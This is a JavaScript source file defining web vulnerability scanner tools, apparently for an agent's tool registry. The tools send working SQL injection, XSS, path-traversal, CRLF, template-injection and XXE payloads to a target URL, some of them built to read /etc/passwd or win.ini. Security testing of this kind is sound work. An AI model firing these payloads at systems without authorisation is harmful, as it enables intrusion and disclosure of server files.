import { defineTool } from "../registry.js";
import { headerValue, httpRequest } from "../lib/http.js";
import { buildCtx, ctxBaseline, ctxRequest, previewBody, responseDiff, similarity } from "../lib/web.js";
import { toInt, truncate, unique } from "../lib/util.js";

function requireParams(ctx) {
  if (!ctx.params.length) throw new Error("no parameters found to test — include a query string or pass params=[name1,name2] (and data for POST)");
  return ctx.params.slice(0, 12);
}

function markerFor(prefix = "nyx") {
  return `${prefix}${Math.random().toString(36).slice(2, 10)}`;
}

/* -------------------------------- sqli_scan ------------------------------ */

const SQL_ERROR_PATTERNS = [
  { dbms: "MySQL", re: /SQL syntax.*?MySQL|check the manual that corresponds to your (?:MySQL|MariaDB) server|Warning:\s*mysql_|MySqlException|valid MySQL result|mysqli?_|MariaDB server version/i },
  { dbms: "PostgreSQL", re: /PostgreSQL.*?ERROR|WARNING:\s*unterminated quoted string|pg_query\(\)|PSQLException|unterminated quoted string at or near|syntax error at or near/i },
  { dbms: "MSSQL", re: /Driver.*?SQL[\s_-]*Server|OLE DB.*?SQL Server|SQLServer JDBC|Unclosed quotation mark after the character string|Incorrect syntax near|Microsoft SQL Server/i },
  { dbms: "Oracle", re: /ORA-\d{4,5}|quoted string not properly terminated|Oracle.*?Driver|ORA-00933|ORA-01756/i },
  { dbms: "SQLite", re: /SQLite\/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|SQLITE_ERROR|near ".*?": syntax error/i },
  { dbms: "Generic SQL", re: /SQLSTATE\[|You have an error in your SQL syntax|invalid input syntax for type|Division by zero|SQL command not properly ended/i },
];

defineTool({
  id: "sqli_scan",
  label: "SQL injection scanner",
  group: "web",
  brief: "Error-based, boolean-based and optional time-based SQLi detection across GET/POST form/JSON parameters.",
  description:
    "Test web parameters for SQL injection. Sends quote/comment payloads and matches DBMS-specific error signatures for MySQL/MariaDB, PostgreSQL, MSSQL, Oracle and SQLite (error-based); sends true/false predicate pairs and compares responses for boolean-based injection; optionally sends SLEEP/pg_sleep/WAITFOR DELAY payloads and measures response time (time-based). Supports GET query, form-urlencoded, JSON and raw bodies.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL (include query params for GET)" },
      params: { type: "string", description: "Optional comma-separated parameter names (defaults to all query/body keys)" },
      method: { type: "string", enum: ["GET", "POST", "PUT", "PATCH"], description: "HTTP method" },
      data: { type: "string", description: "POST/PUT body (form-urlencoded or JSON)" },
      headers: { type: "object", description: "Optional headers (e.g. Content-Type, Cookie, Authorization)" },
      time_based: { type: "boolean", description: "Enable time-based blind checks (adds ~18s per parameter, default false)" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 12000, max 30000)" },
    },
    required: ["url"],
  },
  timeoutMs: 180000,
  async execute(args) {
    const ctx = buildCtx(args);
    const params = requireParams(ctx);
    const timeoutMs = toInt(args.timeout_ms, 12000, 2000, 30000);
    const baseline = await ctxBaseline(ctx, { timeoutMs });
    const findings = [];
    const tests = [];
    for (const param of params) {
      if (findings.length >= 25) break;
      // Error-based
      for (const payload of ["'", "\"", "\\", "')", "' OR '1'='1' -- -"]) {
        try {
          const res = await ctxRequest(ctx, param, payload, { timeoutMs });
          const m = SQL_ERROR_PATTERNS.find((p) => p.re.test(res.body));
          tests.push({ param, technique: "error", payload, status: res.status });
          if (m) {
            const snippet = res.body.match(m.re)?.[0] || m.re.source;
            findings.push({ type: "error_based", dbms: m.dbms, param, payload, status: res.status, confidence: "high", evidence: truncate(snippet, 200), context: truncate(res.body.slice(Math.max(0, (res.body.search(m.re) || 0) - 120), (res.body.search(m.re) || 0) + 220), 350) });
            break;
          }
        } catch { /* next */ }
      }
      // Boolean-based
      try {
        const trueRes = await ctxRequest(ctx, param, "' AND '1'='1", { timeoutMs });
        const falseRes = await ctxRequest(ctx, param, "' AND '1'='2", { timeoutMs });
        const trueDiff = responseDiff(baseline, trueRes);
        const falseDiff = responseDiff(baseline, falseRes);
        const diffTF = responseDiff(trueRes, falseRes);
        tests.push({ param, technique: "boolean", true_status: trueRes.status, false_status: falseRes.status, true_sim: trueDiff.similarity, false_sim: falseDiff.similarity });
        const trueMatchesBase = trueDiff.same_status && trueDiff.similarity >= 0.97;
        const falseDiffers = !diffTF.same_hash && diffTF.similarity < 0.97;
        if (trueMatchesBase && falseDiffers) {
          findings.push({ type: "boolean_blind", dbms: "unknown", param, true_payload: "' AND '1'='1", false_payload: "' AND '1'='2", true_status: trueRes.status, false_status: falseRes.status, similarity_true_vs_baseline: trueDiff.similarity, similarity_true_vs_false: diffTF.similarity, confidence: "medium", note: "true predicate matches baseline while false predicate changes the response" });
        }
      } catch { /* next */ }
      // Time-based
      if (args.time_based === true) {
        const delayMs = 3000;
        const timeouts = Math.max(timeoutMs, delayMs + 5000);
        let baseMs = baseline.elapsedMs;
        try {
          const b2 = await ctxBaseline(ctx, { timeoutMs: timeouts });
          baseMs = Math.min(baseMs, b2.elapsedMs);
        } catch { /* noop */ }
        for (const [dbms, payload] of [
          ["MySQL/MariaDB", "' AND SLEEP(3)-- -"],
          ["PostgreSQL", "' AND pg_sleep(3)-- -"],
          ["MSSQL", "'; WAITFOR DELAY '0:0:3'-- -"],
          ["MySQL (OR)", "' OR SLEEP(3)#"],
        ]) {
          try {
            const started = Date.now();
            const res = await ctxRequest(ctx, param, payload, { timeoutMs: timeouts });
            const elapsed = Date.now() - started;
            tests.push({ param, technique: "time", payload, elapsed_ms: elapsed });
            if (res.elapsedMs >= baseMs + 2200) {
              findings.push({ type: "time_based_blind", dbms, param, payload, baseline_ms: baseMs, probe_ms: res.elapsedMs, confidence: "medium", note: "response delayed by the injected sleep; confirm manually to rule out server load" });
              break;
            }
          } catch { /* next */ }
        }
      }
    }
    return {
      url: ctx.url.toString(),
      method: ctx.method,
      tested_params: params,
      baseline: { status: baseline.status, bytes: baseline.bytes, elapsed_ms: baseline.elapsedMs },
      test_count: tests.length,
      vulnerable: findings.length > 0,
      findings,
      tests,
    };
  },
});

/* --------------------------------- xss_scan ------------------------------ */

defineTool({
  id: "xss_scan",
  label: "XSS scanner",
  group: "web",
  brief: "Reflected XSS detection with context-breaking payloads and unescaped marker checks across parameters.",
  description:
    "Test parameters for reflected cross-site scripting. Injects unique-marker payloads across HTML contexts (plain tag, double-quote attribute break, single-quote attribute break, script tag, javascript: URL) through GET, form, JSON or raw request bodies, then checks whether the payload reflects unescaped or HTML-encoded. Reports evidence snippets and response content type.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL (with query params for GET)" },
      params: { type: "string", description: "Optional comma-separated parameter names" },
      method: { type: "string", enum: ["GET", "POST", "PUT", "PATCH"], description: "HTTP method" },
      data: { type: "string", description: "Request body (form-urlencoded or JSON)" },
      headers: { type: "object", description: "Optional request headers" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 10000, max 25000)" },
    },
    required: ["url"],
  },
  timeoutMs: 90000,
  async execute(args) {
    const ctx = buildCtx(args);
    const params = requireParams(ctx);
    const timeoutMs = toInt(args.timeout_ms, 10000, 2000, 25000);
    const baseline = await ctxBaseline(ctx, { timeoutMs });
    const marker = markerFor("nyxXSS");
    const payloads = [
      { kind: "html_tag", value: `<${marker}>`, strongCheck: (b) => b.includes(`<${marker}>`) },
      { kind: "attr_double", value: `"><${marker}>`, strongCheck: (b) => b.includes(`"><${marker}>`) },
      { kind: "attr_single", value: `'><${marker}>`, strongCheck: (b) => b.includes(`'><${marker}>`) },
      { kind: "script_tag", value: `<script>${marker}</script>`, strongCheck: (b) => b.includes(`<script>${marker}</script>`) },
      { kind: "js_uri", value: `javascript:${marker}=1`, strongCheck: (b) => /href=["']?javascript:nyxXSS/i.test(b) || b.includes(`"javascript:${marker}=1"`) || b.includes(`'javascript:${marker}=1'`) },
    ];
    const findings = [];
    const checks = [];
    for (const param of params) {
      for (const p of payloads) {
        try {
          const res = await ctxRequest(ctx, param, p.value, { timeoutMs });
          const strong = p.strongCheck(res.body);
          const markerPresent = res.body.includes(marker);
          const encoded = res.body.includes("&lt;" + marker) || res.body.includes("&quot;&gt;&lt;" + marker) || res.body.includes("&#x3C;" + marker) || res.body.includes("&#60;" + marker);
          const ct = res.headers["content-type"] || "";
          const htmlLike = /html|xml|javascript|text\/plain/i.test(ct) || !ct;
          checks.push({ param, kind: p.kind, status: res.status, reflected: markerPresent, raw_unescaped: strong, html_encoded: encoded && !strong });
          const baselineAlready = baseline.body.includes(marker);
          if (strong && !baselineAlready && htmlLike) {
            const idx = res.body.indexOf(`<${marker}>`) >= 0 ? res.body.indexOf(`<${marker}>`) : res.body.indexOf(marker);
            findings.push({
              type: "reflected_xss",
              param,
              context: p.kind,
              payload: p.value,
              status: res.status,
              content_type: ct,
              confidence: p.kind === "js_uri" ? "medium" : "high",
              evidence: truncate(res.body.slice(Math.max(0, idx - 100), idx + 180).replace(/\s+/g, " "), 320),
            });
            break;
          }
        } catch { /* next */ }
      }
    }
    return {
      url: ctx.url.toString(),
      method: ctx.method,
      tested_params: params,
      marker,
      baseline_status: baseline.status,
      vulnerable: findings.length > 0,
      findings,
      checks,
    };
  },
});

/* --------------------------------- lfi_scan ------------------------------ */

function decodePhpFilter(body) {
  const chunks = String(body || "").match(/[A-Za-z0-9+/]{60,}={0,2}/g) || [];
  for (const c of chunks.slice(0, 4)) {
    try {
      const dec = Buffer.from(c, "base64").toString("utf8");
      if (/root:[x*!]:0:0:/.test(dec) || /<\?php/.test(dec)) return dec;
    } catch { /* noop */ }
  }
  return null;
}

defineTool({
  id: "lfi_scan",
  label: "Local file inclusion scanner",
  group: "web",
  brief: "Detect LFI/path traversal with Unix/Windows payloads, encoding bypasses and PHP filter base64 extraction.",
  description:
    "Test parameters for local file inclusion and path traversal using real payloads: ../../etc/passwd variants, double-dot-slash bypass, URL-encoded traversal, absolute paths, Windows win.ini backslash/forward-slash paths, and php://filter base64 resource extraction. Confirms by matching /etc/passwd or win.ini contents (including decoded base64) and reports extracted file previews.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL (with query params for GET)" },
      params: { type: "string", description: "Optional comma-separated parameter names" },
      method: { type: "string", enum: ["GET", "POST", "PUT", "PATCH"], description: "HTTP method" },
      data: { type: "string", description: "Request body (form-urlencoded or JSON)" },
      headers: { type: "object", description: "Optional request headers" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 10000, max 25000)" },
    },
    required: ["url"],
  },
  timeoutMs: 90000,
  async execute(args) {
    const ctx = buildCtx(args);
    const params = requireParams(ctx);
    const timeoutMs = toInt(args.timeout_ms, 10000, 2000, 25000);
    const baseline = await ctxBaseline(ctx, { timeoutMs });
    const payloads = [
      { name: "unix_traversal", value: "../../../../../../../../etc/passwd" },
      { name: "unix_bypass_dots", value: "....//....//....//....//....//....//etc/passwd" },
      { name: "unix_encoded", value: "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd" },
      { name: "unix_absolute", value: "/etc/passwd" },
      { name: "windows_traversal", value: "..\\..\\..\\..\\..\\..\\windows\\win.ini" },
      { name: "windows_forward", value: "../../../../../../windows/win.ini" },
      { name: "php_filter_passwd", value: "php://filter/convert.base64-encode/resource=/etc/passwd" },
      { name: "php_filter_index", value: "php://filter/convert.base64-encode/resource=index.php" },
    ];
    const findings = [];
    const checks = [];
    for (const param of params) {
      for (const p of payloads) {
        try {
          const res = await ctxRequest(ctx, param, p.value, { timeoutMs });
          let evidence = null;
          let kind = null;
          if (/root:[x*!]:0:0:/.test(res.body) && !/root:[x*!]:0:0:/.test(baseline.body)) {
            evidence = res.body.match(/root:[x*!]:0:0:[^\n]{0,120}/)?.[0];
            kind = "unix_passwd";
          } else if (/\[fonts\]/i.test(res.body) && /\[extensions\]/i.test(res.body) && !/\[fonts\]/i.test(baseline.body)) {
            evidence = res.body.match(/\[fonts\][\s\S]{0,120}/i)?.[0];
            kind = "windows_winini";
          } else if (p.name.startsWith("php_filter")) {
            const dec = decodePhpFilter(res.body);
            if (dec && (/root:[x*!]:0:0:/.test(dec) || /<\?php/.test(dec))) {
              evidence = truncate(dec.replace(/\u0000/g, ""), 400);
              kind = "php_filter_base64";
            }
          }
          checks.push({ param, payload: p.name, status: res.status, bytes: res.bytes });
          if (evidence) {
            findings.push({ type: kind, param, payload: p.value, status: res.status, confidence: "high", evidence: truncate(evidence, 400), content_type: res.headers["content-type"], bytes: res.bytes });
            break;
          }
        } catch { /* next */ }
      }
    }
    return {
      url: ctx.url.toString(),
      method: ctx.method,
      tested_params: params,
      baseline_status: baseline.status,
      vulnerable: findings.length > 0,
      findings,
      checks,
    };
  },
});

/* ---------------------------- open_redirect_scan ------------------------- */

const REDIRECT_PARAMS = ["next", "url", "uri", "redirect", "redirect_uri", "redirect_url", "return", "returnUrl", "return_url", "returnTo", "goto", "dest", "destination", "target", "continue", "callback", "callbackUrl", "callback_url", "forward", "to", "link", "redir", "r", "view", "checkout_url", "success_url", "cancel_url"];

defineTool({
  id: "open_redirect_scan",
  label: "Open redirect scanner",
  group: "web",
  brief: "Test redirect/return URL parameters with off-domain payloads, protocol-relative and meta/JS redirects.",
  description:
    "Test a URL for open redirect vulnerabilities. If no redirect-style parameter exists, probes 27 common redirect parameter names. Sends off-domain payloads (https://evil.nyx.test/, //evil.nyx.test/, backslash and encoded variants), does not auto-follow redirects, and checks Location headers, meta refresh and JavaScript redirects for navigation to the external test domain.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL" },
      params: { type: "string", description: "Optional comma-separated parameter names (defaults to URL params or common redirect params)" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 9000, max 20000)" },
    },
    required: ["url"],
  },
  timeoutMs: 90000,
  async execute(args) {
    const probeCtx = buildCtx({ ...args, method: "GET", data: undefined });
    const params = probeCtx.params.length ? probeCtx.params : REDIRECT_PARAMS;
    const timeoutMs = toInt(args.timeout_ms, 9000, 2000, 20000);
    const external = "evil.nyx.test";
    const payloads = [
      { name: "absolute", value: `https://${external}/` },
      { name: "protocol_relative", value: `//${external}/` },
      { name: "backslash", value: `https://${external}\\@target/` },
      { name: "triple_slash", value: `https:///\\${external}/` },
      { name: "at_confusion", value: `https://${external}@example.com/` },
      { name: "scheme_relative_encoded", value: `https:%2f%2f${external}/` },
    ];
    const findings = [];
    const checks = [];
    for (const param of params.slice(0, 40)) {
      for (const p of payloads) {
        try {
          const res = await ctxRequest(probeCtx, param, p.value, { timeoutMs, followRedirects: false });
          const loc = headerValue(res.headers, "location") || "";
          let externalNav = false;
          let via = null;
          if (loc) {
            try {
              const u = new URL(loc, probeCtx.url);
              if (u.hostname === external || u.hostname.endsWith("." + external)) { externalNav = true; via = "location"; }
            } catch { /* noop */ }
            if (!externalNav && loc.includes(external) && p.name === "at_confusion") { externalNav = true; via = "location_userinfo"; }
          }
          if (!externalNav) {
            const meta = res.body.match(/<meta[^>]+http-equiv=["']?refresh["']?[^>]+url=([^"'>\s]+)/i)?.[1];
            if (meta && (meta.includes(external))) { externalNav = true; via = "meta_refresh"; }
            const js = res.body.match(/(?:window\.|document\.)?location(?:\.href)?\s*=\s*["']([^"']+)["']/i)?.[1];
            if (js && (js.includes(external))) { externalNav = true; via = "javascript_location"; }
          }
          checks.push({ param, payload: p.name, status: res.status, location: loc || undefined });
          if (externalNav) {
            findings.push({ type: "open_redirect", param, payload: p.value, status: res.status, via, location: loc || undefined, confidence: p.name === "at_confusion" || p.name === "backslash" ? "medium" : "high", evidence: truncate(loc || res.body.slice(res.body.indexOf(external) - 60, res.body.indexOf(external) + 80), 240) });
            break;
          }
        } catch { /* next */ }
      }
    }
    return {
      url: probeCtx.url.toString(),
      tested_params: params.slice(0, 40),
      vulnerable: findings.length > 0,
      findings,
      checks,
    };
  },
});

/* --------------------------------- crlf_scan ----------------------------- */

defineTool({
  id: "crlf_scan",
  label: "CRLF injection scanner",
  group: "web",
  brief: "Test parameters for CRLF/header injection with injected response headers, cookies and redirects.",
  description:
    "Test parameters for CRLF injection / HTTP response splitting. Injects carriage-return-line-feed sequences followed by new headers (X-Nyx-Injected, Set-Cookie, Location) through the target parameter and checks whether the injected headers actually appear in the HTTP response or redirect. Supports GET, form, JSON and raw bodies.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL (with query params for GET)" },
      params: { type: "string", description: "Optional comma-separated parameter names" },
      method: { type: "string", enum: ["GET", "POST", "PUT", "PATCH"], description: "HTTP method" },
      data: { type: "string", description: "Request body" },
      headers: { type: "object", description: "Optional request headers" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 9000, max 20000)" },
    },
    required: ["url"],
  },
  timeoutMs: 90000,
  async execute(args) {
    const ctx = buildCtx(args);
    const params = requireParams(ctx);
    const timeoutMs = toInt(args.timeout_ms, 9000, 2000, 20000);
    const marker = markerFor("nyxcrlf");
    const payloads = [
      { name: "header_injection", value: `nyx\r\nX-Nyx-Injected: ${marker}` },
      { name: "cookie_injection", value: `nyx\r\nSet-Cookie: ${marker}=1; Path=/` },
      { name: "location_injection", value: `nyx\r\nLocation: https://evil.nyx.test/${marker}` },
      { name: "double_encoded", value: `nyx%0d%0aX-Nyx-Injected:%20${marker}` },
      { name: "lf_only", value: `nyx\nX-Nyx-Injected: ${marker}` },
    ];
    const findings = [];
    const checks = [];
    for (const param of params) {
      for (const p of payloads) {
        try {
          const res = await ctxRequest(ctx, param, p.value, { timeoutMs, followRedirects: false });
          const hdr = res.headers["x-nyx-injected"] || "";
          const cookies = (res.setCookies || []).join("\n");
          const loc = headerValue(res.headers, "location") || "";
          const injectedHeader = hdr.includes(marker);
          const injectedCookie = cookies.includes(marker);
          const injectedLocation = loc.includes("evil.nyx.test") && loc.includes(marker);
          checks.push({ param, payload: p.name, status: res.status });
          if (injectedHeader || injectedCookie || injectedLocation) {
            findings.push({
              type: injectedLocation ? "response_splitting_redirect" : injectedCookie ? "cookie_injection" : "header_injection",
              param,
              payload: p.value,
              status: res.status,
              confidence: "high",
              evidence: injectedLocation ? `Location: ${truncate(loc, 200)}` : injectedHeader ? `X-Nyx-Injected: ${truncate(hdr, 160)}` : `Set-Cookie contains ${marker}`,
            });
            break;
          }
        } catch { /* next */ }
      }
    }
    return {
      url: ctx.url.toString(),
      method: ctx.method,
      tested_params: params,
      marker,
      vulnerable: findings.length > 0,
      findings,
      checks,
    };
  },
});

/* --------------------------------- ssti_scan ----------------------------- */

const SSTI_PAYLOADS = [
  { name: "jinja2_twig_nunjucks", engines: "Jinja2, Twig, Nunjucks, Pebble", value: "{{1337*1337}}", expect: "1787569" },
  { name: "freemarker_el_thymeleaf", engines: "Freemarker, JSP EL, Thymeleaf, Spring EL", value: "${1337*1337}", expect: "1787569" },
  { name: "erb_ejs", engines: "ERB (Ruby), EJS (Node)", value: "<%= 1337*1337 %>", expect: "1787569" },
  { name: "spel_jsf", engines: "Spring EL / JSF EL", value: "#{1337*1337}", expect: "1787569" },
  { name: "handlebars_mustache_like", engines: "Handlebars-style", value: "${{1337*1337}}", expect: "1787569" },
  { name: "jinja_string_multiply", engines: "Jinja2, Twig", value: "{{7*'7'}}", expect: "7777777" },
  { name: "smarty", engines: "Smarty (PHP)", value: "{php}echo 1337*1337;{/php}", expect: "1787569" },
  { name: "razor", engines: "Razor (ASP.NET)", value: "@(1337*1337)", expect: "1787569" },
  { name: "el_simple", engines: "JSP EL / Thymeleaf", value: "${7*7}", expect: "49" },
];

defineTool({
  id: "ssti_scan",
  label: "SSTI scanner",
  group: "web",
  brief: "Server-side template injection detection with arithmetic probes for Jinja2, Twig, Freemarker, ERB, Smarty, Razor.",
  description:
    "Test parameters for server-side template injection using arithmetic expression payloads for major template engines (Jinja2, Twig, Nunjucks, Freemarker, JSP EL, Thymeleaf, Spring EL, ERB, EJS, Smarty, Razor, JSF). Confirms by looking for the computed product (1787569 or 7777777) in the response when it is absent from the baseline, and maps successful payloads to likely engines.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL (with query params for GET)" },
      params: { type: "string", description: "Optional comma-separated parameter names" },
      method: { type: "string", enum: ["GET", "POST", "PUT", "PATCH"], description: "HTTP method" },
      data: { type: "string", description: "Request body (form-urlencoded or JSON)" },
      headers: { type: "object", description: "Optional request headers" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 10000, max 25000)" },
    },
    required: ["url"],
  },
  timeoutMs: 90000,
  async execute(args) {
    const ctx = buildCtx(args);
    const params = requireParams(ctx);
    const timeoutMs = toInt(args.timeout_ms, 10000, 2000, 25000);
    const baseline = await ctxBaseline(ctx, { timeoutMs });
    const findings = [];
    const checks = [];
    for (const param of params) {
      for (const p of SSTI_PAYLOADS) {
        try {
          const res = await ctxRequest(ctx, param, p.value, { timeoutMs });
          const baselineHas = new RegExp(`(^|[^0-9])${p.expect}([^0-9]|$)`).test(baseline.body);
          const matchIdx = res.body.search(new RegExp(`(^|[^0-9])${p.expect}([^0-9]|$)`));
          const evaluated = matchIdx >= 0 && !baselineHas;
          checks.push({ param, payload: p.name, status: res.status, evaluated });
          if (evaluated) {
            findings.push({
              type: "ssti",
              param,
              payload: p.value,
              expected_output: p.expect,
              likely_engines: p.engines,
              status: res.status,
              confidence: "high",
              evidence: truncate(res.body.slice(Math.max(0, matchIdx - 90), matchIdx + 130).replace(/\s+/g, " "), 260),
            });
          }
        } catch { /* next */ }
      }
    }
    const engines = unique(findings.flatMap((f) => f.likely_engines.split(", ")));
    return {
      url: ctx.url.toString(),
      method: ctx.method,
      tested_params: params,
      baseline_status: baseline.status,
      vulnerable: findings.length > 0,
      likely_engines: engines,
      findings,
      checks,
    };
  },
});

/* --------------------------------- xxe_scan ------------------------------ */

defineTool({
  id: "xxe_scan",
  label: "XXE scanner",
  group: "web",
  brief: "Test XML endpoints for in-band XXE file disclosure (/etc/passwd, win.ini, php://filter base64).",
  description:
    "Send real XML External Entity payloads to an XML-accepting endpoint. Tests classic external-entity file read for /etc/passwd and Windows win.ini, PHP filter base64 encoding of /etc/passwd, and a parameter-entity variant. Supports a custom XML body template using {{XXE}} or &xxe; placeholders. Confirms disclosure by matching file contents (or decoding base64) in the response.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "XML endpoint URL" },
      data: { type: "string", description: "Optional XML body template; use {{XXE}} or &xxe; where the entity should be expanded" },
      headers: { type: "object", description: "Optional headers (Content-Type defaults to application/xml)" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 10000, max 25000)" },
    },
    required: ["url"],
  },
  timeoutMs: 90000,
  async execute(args) {
    const url = normalizeXmlUrl(args.url);
    const timeoutMs = toInt(args.timeout_ms, 10000, 2000, 25000);
    const headers = { "Content-Type": "application/xml", Accept: "*/*", ...(args.headers && typeof args.headers === "object" ? args.headers : {}) };
    const template = typeof args.data === "string" && args.data.trim()
      ? args.data.includes("{{XXE}}")
        ? args.data.split("{{XXE}}").join("&xxe;")
        : args.data.includes("&xxe;")
          ? args.data
          : `<root><nyx>&xxe;</nyx></root>`
      : `<root><nyx>&xxe;</nyx></root>`;
    const injectDoctype = (xml, doctype) => {
      const decl = xml.match(/^\s*<\?xml[^>]*\?>/i)?.[0] || "";
      return decl ? `${decl}\n${doctype}\n${xml.slice(decl.length).trim()}` : `${doctype}\n${xml}`;
    };
    const payloads = [
      { name: "unix_passwd", doctype: `<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` },
      { name: "windows_winini", doctype: `<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>` },
      { name: "php_filter_passwd", doctype: `<!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>` },
      { name: "file_uri_host", doctype: `<!DOCTYPE root [<!ENTITY xxe SYSTEM "file://localhost/etc/passwd">]>` },
      { name: "parameter_entity", doctype: `<!DOCTYPE root [<!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>"> %eval; %exfil; <!ENTITY xxe "nyx-xxe-probe">]>` },
    ];
    const findings = [];
    const checks = [];
    for (const p of payloads) {
      const body = injectDoctype(template, p.doctype);
      try {
        const res = await httpRequest(url, { method: "POST", headers, body, timeoutMs, maxBytes: 500000, followRedirects: false });
        let evidence = null;
        let kind = p.name;
        if (/root:[x*!]:0:0:/.test(res.body)) { evidence = res.body.match(/root:[x*!]:0:0:[^\n]{0,120}/)?.[0]; kind = p.name === "php_filter_passwd" ? "php_filter_passwd" : "unix_passwd"; }
        else if (/\[fonts\]/i.test(res.body) && /\[extensions\]/i.test(res.body)) { evidence = res.body.match(/\[fonts\][\s\S]{0,120}/i)?.[0]; }
        else if (p.name === "php_filter_passwd") {
          for (const c of (res.body.match(/[A-Za-z0-9+/]{60,}={0,2}/g) || []).slice(0, 4)) {
            try {
              const dec = Buffer.from(c, "base64").toString("utf8");
              if (/root:[x*!]:0:0:/.test(dec)) { evidence = dec.match(/root:[x*!]:0:0:[^\n]{0,120}/)?.[0]; break; }
            } catch { /* noop */ }
          }
        }
        if (!evidence && /(?:failed to load external entity|external entity|DOCTYPE.*(?:disallowed|not allowed)|XML parsing error|simplexml_load|DOMDocument)/i.test(res.body)) {
          findings.push({ type: "xxe_error_signal", payload_name: p.name, status: res.status, confidence: "low", note: "parser errors reference external entities/DTD; manual confirmation needed", evidence: truncate(previewBody(res, 260), 260) });
        }
        checks.push({ payload: p.name, status: res.status, bytes: res.bytes });
        if (evidence) {
          findings.push({ type: "xxe_file_disclosure", payload_name: p.name, payload: body, status: res.status, confidence: "high", evidence: truncate(evidence, 400), content_type: res.headers["content-type"] });
          break;
        }
      } catch (e) {
        checks.push({ payload: p.name, error: String(e.message || e) });
      }
    }
    return { url, content_type: headers["Content-Type"], template_used: template, vulnerable: findings.some((f) => f.confidence === "high"), findings, checks };
  },
});

function normalizeXmlUrl(value) {
  const raw = String(value || "").trim();
  if (!raw) throw new Error("url is required");
  return /^https?:\/\//i.test(raw) ? raw : `http://${raw}`;
}
